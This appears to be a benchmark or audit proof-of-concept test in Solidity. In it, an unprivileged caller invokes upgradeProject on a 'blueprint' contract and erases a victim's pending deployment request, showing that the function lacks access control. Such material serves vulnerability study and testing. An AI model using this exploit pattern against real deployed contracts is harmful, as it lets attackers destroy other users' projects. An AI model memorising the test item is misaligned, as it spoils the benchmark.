// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server";

        // Victim creates project and pending deployment request
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertGt(beforeList.length, 0, "no deployment before attack");
        assertEq(beforeList[0], requestID, "requestID not in deployment list");

        // Unprivileged attacker resets the project via missing access control
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: deployment request linkage erased
        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(afterList.length, 0, "deployment not erased by attacker");
    }
}
